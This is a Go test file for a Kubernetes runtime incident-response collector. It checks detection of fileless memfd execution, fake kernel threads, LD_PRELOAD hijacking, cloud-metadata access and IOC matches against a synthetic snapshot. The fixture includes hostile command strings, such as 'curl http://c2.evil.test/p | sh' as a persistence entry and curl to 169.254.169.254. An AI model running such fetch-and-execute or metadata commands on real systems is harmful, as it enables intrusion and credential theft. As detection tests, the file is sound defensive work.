package ir

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
)

func TestCollectorScriptNoAwkAndNodeEnhancedChecks(t *testing.T) {
	podScript := buildCollectorScript("", false, []string{"/tmp/.dropper"})
	if strings.Contains(podScript, "awk ") || strings.Contains(podScript, "awk\t") {
		t.Fatalf("collector script must not depend on awk for minimal/busybox containers")
	}
	for _, want := range []string{markerProcs, markerProcMeta, markerTCP4, markerUDP4, markerRAW4, markerFileHashes, "LD_PRELOAD", "serviceaccount/token"} {
		if !strings.Contains(podScript, want) {
			t.Errorf("pod collector script missing %q", want)
		}
	}

	nodeScript := buildCollectorScript("/host", true, []string{"/tmp/.evil"})
	for _, want := range []string{"/host/etc/systemd/system", "/host/etc/cron.d", "/host/etc/profile.d", "/host/home/*/.ssh/authorized_keys", "/host/var/lib/kubelet/config.yaml", markerModules} {
		if !strings.Contains(nodeScript, want) {
			t.Errorf("node collector script missing %q", want)
		}
	}
}

func TestFalcoTraceeRuntimeDetectionsSocketCorrelationAndIOCFile(t *testing.T) {
	// Verify CapEff bitmask decoder
	caps := ParseCapEffHex("0000003fffffffff")
	capSet := map[string]bool{}
	for _, c := range caps {
		capSet[c] = true
	}
	for _, want := range []string{"CAP_SYS_ADMIN", "CAP_SYS_PTRACE", "CAP_SYS_MODULE", "CAP_DAC_READ_SEARCH"} {
		if !capSet[want] {
			t.Fatalf("ParseCapEffHex missing expected capability %s (got %v)", want, caps)
		}
	}

	// Craft synthetic runtime snapshot covering all 6 Falco/Tracee detection classes + benign upgrade + real kthread:
	// IMDS 169.254.169.254 = 0xA9 0xFE 0xA9 0xFE -> little-endian "FEA9FEA9", port 80 = 0x0050
	// Local 10.244.1.5 = 0501F40A, port 40000 = 0x9C40
	// Raw socket local 0.0.0.0:0 remote 0.0.0.0:0 inode 99002
	// UDP4 external 8.8.8.8:53 -> 08080808:0035 inode 99003
	cid := "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
	raw := strings.Join([]string{
		markerProcs,
		"2|0|0||[kthreadd]",
		"3|2|0||[kworker/0:0]", // REAL kernel thread (PPID=2, Exe="") -> must NOT alert!
		"10|1|33|/usr/sbin/nginx (deleted)|nginx: worker process", // Benign package upgrade -> MEDIUM/LOW
		"20|10|33|/bin/sh|/bin/sh -c curl http://c2.evil.test/stage.sh",
		"21|20|33|/usr/bin/curl|curl -s http://169.254.169.254/latest/meta-data/",
		"55|1|0|/tmp/.hidden|[kworker/0:1]", // FAKE kernel thread (PPID=1, Exe!="") -> CRITICAL!
		"66|1|0|memfd:payload (deleted)|/proc/self/fd/3", // memfd fileless -> CRITICAL!
		markerProcMeta,
		"10|0000000000000000|1|2|0::/kubepods.slice/cri-containerd-" + cid + ".scope|||",
		"20|0000003fffffffff|0|0|0::/kubepods.slice/cri-containerd-" + cid + ".scope|||LD_PRELOAD=/tmp/hook.so",
		"21|0000000000000000|0|0|0::/kubepods.slice/cri-containerd-" + cid + ".scope|99001,99003|/var/run/secrets/kubernetes.io/serviceaccount/token|",
		"55|0000000000000000|0|0|0::/system.slice/ssh.service|99002||",
		markerTCP4,
		"  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
		"   0: 0501F40A:9C40 FEA9FEA9:0050 01 00000000:00000000 00:00000000 00000000    33        0 99001",
		markerUDP4,
		"  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
		"   0: 0501F40A:9C41 08080808:0035 01 00000000:00000000 00:00000000 00000000    33        0 99003",
		markerRAW4,
		"  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
		"   0: 00000000:0001 00000000:0000 07 00000000:00000000 00:00000000 00000000     0        0 99002",
		markerFiles,
		"/tmp: -rwxr-xr-x 1 root root 4096 Dec 2 10:00 /tmp/.dropper",
		markerFileHashes,
		"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa  /tmp/.dropper",
		markerPersistence,
		"systemd-unit: /host/etc/systemd/system/backdoor.service -> ExecStart=/bin/sh -c 'curl http://c2.evil.test/p | sh'",
		markerModules,
		"nf_tables 262144 4 - Live 0xffffffffc0100000",
	}, "\n")

	parsed := ParseCollectorOutputFull(raw)
	if len(parsed.Processes) != 7 {
		t.Fatalf("expected 7 parsed processes, got %d", len(parsed.Processes))
	}
	if len(parsed.Connections) != 3 {
		t.Fatalf("expected 3 connections (tcp4+udp4+raw4), got %d: %+v", len(parsed.Connections), parsed.Connections)
	}
	// Verify socket-to-PID correlation
	if parsed.Connections[0].PID != "21" || parsed.Connections[0].Process != "curl" {
		t.Fatalf("expected IMDS TCP socket correlated to pid=21(curl), got %+v", parsed.Connections[0])
	}
	if parsed.Connections[1].Proto != "udp" || parsed.Connections[1].PID != "21" {
		t.Fatalf("expected UDP socket correlated to pid=21, got %+v", parsed.Connections[1])
	}
	if parsed.Connections[2].Proto != "raw" || parsed.Connections[2].PID != "55" {
		t.Fatalf("expected RAW socket correlated to pid=55, got %+v", parsed.Connections[2])
	}
	if len(parsed.KernelModules) != 1 || parsed.KernelModules[0] != "nf_tables" {
		t.Fatalf("expected kernel module nf_tables, got %v", parsed.KernelModules)
	}

	// Load offline YAML IOC file
	tmp := t.TempDir()
	iocFile := filepath.Join(tmp, "ioc.yaml")
	iocYAML := `
apiVersion: k666s.io/v1alpha1
kind: IOCPack
spec:
  domains: ["c2.evil.test"]
  sha256s: ["aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"]
`
	if err := os.WriteFile(iocFile, []byte(iocYAML), 0o600); err != nil {
		t.Fatal(err)
	}
	ioc, err := LoadIOCFile(iocFile)
	if err != nil {
		t.Fatalf("LoadIOCFile failed: %v", err)
	}

	res := &RuntimeTargetResult{
		Cluster:       "prod-1",
		TargetType:    "Pod",
		Namespace:     "web",
		Name:          "frontend-0",
		Container:     "nginx",
		Processes:     parsed.Processes,
		Connections:   parsed.Connections,
		Files:         parsed.Files,
		FileHashes:    parsed.FileHashes,
		Persistence:   parsed.Persistence,
		KernelModules: parsed.KernelModules,
	}
	alerts := EvaluateRuntimeArtifacts(res, ioc)

	var combined strings.Builder
	foundBenignMedium := false
	for _, al := range alerts {
		combined.WriteString(al.RuleID + "|" + al.Severity.String() + "|" + al.Title + "|" + al.Evidence + "|" + al.ProcessTree + "\n")
		if strings.Contains(al.Title, "Deleted binary in system package path") && al.Severity == SeverityMedium && al.Confidence == "LOW" {
			foundBenignMedium = true
		}
		if al.PID == "3" {
			t.Fatalf("false positive alert fired on real kernel thread PID 3: %+v", al)
		}
	}
	if !foundBenignMedium {
		t.Errorf("expected benign /usr/sbin/nginx (deleted) to downgrade to MEDIUM/LOW, alerts:\n%s", combined.String())
	}

	outStr := combined.String()
	wantSignals := []string{
		"Fileless in-memory execution via memfd",
		"masquerading as kernel thread",
		"Suspicious process spawn: nginx -> sh",
		"nginx -> sh -> curl",
		"high-risk CapEff",
		"Suspicious hijack env",
		"reading ServiceAccount token",
		"cloud metadata service 169.254.169.254:80",
		"pid=21(curl)",
		"Active RAW network socket",
		"Suspicious host persistence command",
		"IOC domain \"c2.evil.test\"",
		"IOC SHA256 hash match: /tmp/.dropper",
	}
	for _, want := range wantSignals {
		if !strings.Contains(outStr, want) {
			t.Errorf("expected runtime signal %q not found in alerts:\n%s", want, outStr)
		}
	}

	// Verify Client-Side Node Pod Metadata Enrichment
	nodeRes := &RuntimeTargetResult{
		Cluster:     "prod-1",
		TargetType:  "Node",
		Name:        "worker-1",
		Processes:   parsed.Processes,
		Connections: parsed.Connections,
	}
	pods := []corev1.Pod{
		{
			ObjectMeta: metav1.ObjectMeta{Name: "payments-0", Namespace: "prod"},
			Status: corev1.PodStatus{
				ContainerStatuses: []corev1.ContainerStatus{
					{Name: "api", Image: "corp/api:v1", ContainerID: "containerd://" + cid},
				},
			},
		},
	}
	EnrichNodeResultWithPods(nodeRes, pods)

	podRefByPID := map[string]string{}
	for _, p := range nodeRes.Processes {
		podRefByPID[p.PID] = p.PodRef
	}
	if podRefByPID["21"] != "[Pod: prod/payments-0 (api)]" {
		t.Fatalf("expected PID 21 enriched to [Pod: prod/payments-0 (api)], got %q", podRefByPID["21"])
	}
	if podRefByPID["55"] != "[Host]" {
		t.Fatalf("expected host sshd-cgroup PID 55 enriched to [Host], got %q", podRefByPID["55"])
	}
	if nodeRes.Connections[0].PodRef != "[Pod: prod/payments-0 (api)]" {
		t.Fatalf("expected correlated socket to inherit PodRef, got %q", nodeRes.Connections[0].PodRef)
	}
}
